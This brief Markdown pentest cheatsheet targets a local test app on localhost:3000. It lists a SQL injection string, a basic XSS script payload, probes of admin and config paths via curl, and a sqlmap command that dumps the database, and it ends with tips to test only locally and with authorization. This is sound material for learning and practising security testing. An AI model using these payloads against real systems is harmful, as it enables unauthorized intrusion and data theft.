# Pentest Cheatsheet

## Useful Commands

### curl
- SQLi: `curl "http://localhost:3000/search?q=' OR '1'='1"`
- XSS: `curl -d "comment=<script>alert('XSS')</script>" http://localhost:3000/comments`
- Admin: `curl http://localhost:3000/admin`
- Config: `curl http://localhost:3000/config`

### sqlmap
- Basic usage: `sqlmap -u "http://localhost:3000/search?q=test" --batch --dump`

## Tips
- Always test in a safe, local environment
- Never attack unauthorized systems
